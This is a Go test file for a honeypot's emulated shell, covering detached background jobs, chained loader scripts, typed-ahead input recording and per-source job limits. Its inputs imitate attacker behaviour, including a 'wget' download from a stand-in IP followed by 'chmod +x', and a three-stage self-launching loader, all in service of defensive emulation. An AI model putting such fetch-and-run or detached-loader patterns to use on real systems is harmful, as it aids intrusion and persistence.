package shell_test

import (
	"context"
	"fmt"
	"io"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
)

// appears waits for a file.
func (h *host) appears(file string, within time.Duration) bool {
	h.t.Helper()
	root := h.deps.Homes.For("198.51.100.7").As(0, 0)
	for end := time.Now().Add(raced.Limit(within)); time.Now().Before(end); time.Sleep(10 * time.Millisecond) {
		if _, err := root.Stat(file); err == nil {
			return true
		}
	}
	return false
}

func TestWhatIsLeftInTheBackgroundGoesOn(t *testing.T) {
	h := newHost(t)
	start := time.Now()
	h.want("nohup sh -c 'sleep 0.6; echo x > /tmp/one' >/dev/null 2>&1 & echo started", "started\n", 0)
	if d := time.Since(start); d > raced.Limit(500*time.Millisecond) {
		t.Errorf("a silenced job held the login for %v", d)
	}
	// Each stage of a loader starts the next and returns.
	h.want(`cd /tmp; echo 'sleep 0.3; echo x > /tmp/last' > c; echo 'sleep 0.3; sh c >/dev/null 2>&1 &' > b; echo 'sleep 0.3; sh b >/dev/null 2>&1 &' > a
		sh a >/dev/null 2>&1 &`, "", 0)
	for _, f := range []string{"/tmp/one", "/tmp/last"} {
		if !h.appears(f, 5*time.Second) {
			t.Errorf("%s never came", f)
		}
	}
}

func TestAnExecGoesOnWithoutItsClient(t *testing.T) {
	h := newHost(t)
	leave := func(src string, why error) {
		ctx, cancel := context.WithCancelCause(t.Context())
		o := h.options("root", io.Discard, io.Discard)
		o.Stays = true
		time.AfterFunc(100*time.Millisecond, func() { cancel(why) })
		start := time.Now()
		shell.New(o).Run(ctx, src)
		if d := time.Since(start); d > raced.Limit(400*time.Millisecond) {
			t.Errorf("%q kept its client for %v", src, d)
		}
	}
	leave("for i in 1 2 3 4 5; do echo $i; sleep 0.1; done; echo done > /tmp/fin", nil)
	if s, _ := h.run("ps -ef >/dev/null; echo $(</proc/loadavg) >/dev/null; echo here"); s != "here\n" {
		t.Errorf("%q", s)
	}
	if !h.appears("/tmp/fin", 5*time.Second) {
		t.Error("the script stopped with its client")
	}
	leave("sleep 0.5; echo x > /tmp/killed", shell.ErrKilled)
	time.Sleep(700 * time.Millisecond)
	if h.appears("/tmp/killed", time.Millisecond) {
		t.Error("what was killed went on")
	}
	if l := h.events(event.Command); !slices.ContainsFunc(l, func(e event.Event) bool { return strings.Contains(e.Command, "/tmp/fin") && e.Data["status"] == 0 }) {
		t.Errorf("%v", l)
	}
}

func TestTypedAheadIsRunOrRecorded(t *testing.T) {
	h := newHost(t)
	r, w := io.Pipe()
	o := h.options("root", io.Discard, io.Discard)
	o.TTY, o.Cols, o.Rows, o.Stdin, o.Stays = true, 80, 24, r, true
	ctx, cancel := context.WithCancel(t.Context())
	go func() {
		_, _ = io.WriteString(w, "sleep 0.4\necho x > /tmp/ahead\nexit\nwget http://203.0.113.9/late\n\x1b[200~chmod +x late\x1b[201~\n")
		_ = w.Close()
		cancel()
	}()
	shell.New(o).Interactive(ctx)
	if !h.appears("/tmp/ahead", 5*time.Second) {
		t.Error("a line typed ahead was not run")
	}
	var ran, not []string
	for end := time.Now().Add(raced.Limit(5 * time.Second)); len(not) < 2 && time.Now().Before(end); time.Sleep(10 * time.Millisecond) {
		ran, not = nil, nil
		for _, e := range h.mem.Events(event.Command) {
			if e.Data["ran"] == false {
				not = append(not, e.Command)
			} else {
				ran = append(ran, e.Command)
			}
		}
	}
	if fmt.Sprint(ran) != "[sleep 0.4 echo x > /tmp/ahead exit]" || fmt.Sprint(not) != "[wget http://203.0.113.9/late chmod +x late]" {
		t.Errorf("ran %q, not %q", ran, not)
	}
}

// TestAJobDoesNotHoldAPipeItDoesNotUse: agents wrap what they run like this, and would wait for the miner.
func TestAJobDoesNotHoldAPipeItDoesNotUse(t *testing.T) {
	h := newHost(t)
	for _, src := range []string{
		"bash -c 'sleep 9 >/dev/null 2>&1 & echo x' | cat",
		"sh -c '{ sleep 9; } >/dev/null 2>&1 & echo x' | cat",
		"x=$(sleep 9 >/dev/null 2>&1 & echo x); echo $x",
		"cat <(sleep 9 >/dev/null 2>&1 & echo x)",
	} {
		start := time.Now()
		h.want(src, "x\n", 0)
		if d := time.Since(start); d > raced.Limit(2*time.Second) {
			t.Errorf("%s took %v", src, d)
		}
	}
}

// TestOnlySoManyGoOn: a source that leaves a job behind each time runs out of room for them.
func TestOnlySoManyGoOn(t *testing.T) {
	h := newHost(t)
	h.src = "198.51.100.8:40000"
	long := raced.Limit(time.Second)
	for i := range 40 {
		h.run(fmt.Sprintf("(sleep %v; echo x > /tmp/job%d) >/dev/null 2>&1 &", long.Seconds(), i))
	}
	time.Sleep(long + raced.Limit(500*time.Millisecond))
	n := 0
	l, _ := h.deps.Homes.For("198.51.100.8").As(0, 0).ReadDir("/tmp")
	for _, f := range l {
		if strings.HasPrefix(f.Name, "job") {
			n++
		}
	}
	if n != 32 {
		t.Errorf("%d of 40 went on, not 32", n)
	}
	h.want("(sleep 0.2; echo x > /tmp/again) >/dev/null 2>&1 &", "", 0) // the room is there again
	time.Sleep(raced.Limit(500 * time.Millisecond))
	if _, err := h.deps.Homes.For("198.51.100.8").As(0, 0).Stat("/tmp/again"); err != nil {
		t.Error(err)
	}
}

func TestApart(t *testing.T) {
	h := newHost(t)
	s := shell.New(h.options("root", io.Discard, io.Discard)).Sys()
	p := &shell.Proc{Sys: s, Name: "cron", Dir: "/"}
	over, _, ok := p.Apart(50*time.Millisecond, func(ctx context.Context, q *shell.Proc) {
		q.Script(ctx, "(sleep 0.3; echo x > /tmp/left) & echo x > /tmp/did")
	})
	if !ok {
		t.Fatal("no room")
	}
	<-over
	if !h.appears("/tmp/did", time.Second) || !h.appears("/tmp/left", 5*time.Second) {
		t.Error("it did not all run")
	}
	_, stop, _ := p.Apart(0, func(ctx context.Context, q *shell.Proc) { q.Script(ctx, "sleep 0.3; echo x > /tmp/stopped") })
	time.Sleep(50 * time.Millisecond)
	stop()
	time.Sleep(400 * time.Millisecond)
	if h.appears("/tmp/stopped", time.Millisecond) {
		t.Error("it was not stopped")
	}
}
